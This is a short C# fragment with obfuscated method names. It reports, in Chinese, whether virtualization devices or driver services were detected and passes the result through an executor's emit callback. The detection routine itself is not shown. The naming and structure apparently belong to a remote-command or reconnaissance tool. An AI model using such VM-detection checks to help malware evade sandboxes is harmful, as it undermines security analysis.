        public static void XA(string cwd, Dictionary<string, object> args,
                                 Executor.EmitFn emit)
        {
            string s = X4();
            Xq(emit, "===== 虚拟化设备 / 驱动服务 =====\n" +
                      (s == null ? "未发现虚拟化痕迹" : "★ " + s) + "\n");
        }
    }
}
